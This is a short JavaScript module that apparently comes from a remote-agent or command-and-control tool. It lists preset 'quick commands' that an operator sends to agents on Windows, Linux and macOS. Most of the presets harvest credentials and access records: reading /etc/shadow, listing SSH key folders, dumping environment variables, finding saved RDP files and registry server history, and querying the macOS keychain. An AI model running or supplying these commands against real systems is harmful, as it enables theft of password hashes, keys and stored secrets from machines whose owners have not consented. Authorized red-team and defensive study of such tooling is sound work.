// Quick commands offered to the operator for each agent platform.
export const quickCommands = {
  windows: ["whoami", "cmd /c set", "cmd /c dir /b /s %USERPROFILE%\\*.rdp 2>nul",
    'cmd /c reg query "HKCU\\Software\\Microsoft\\Terminal Server Client\\Servers" /s 2>nul'],
  linux: ["whoami", "env", "cat /etc/shadow 2>/dev/null", "ls -la ~/.ssh/ 2>/dev/null"],
  darwin: ["whoami", "env", "security find-generic-password -l 2>/dev/null"],
};
export function presetsFor(os) {
  return quickCommands[os] || [];
}
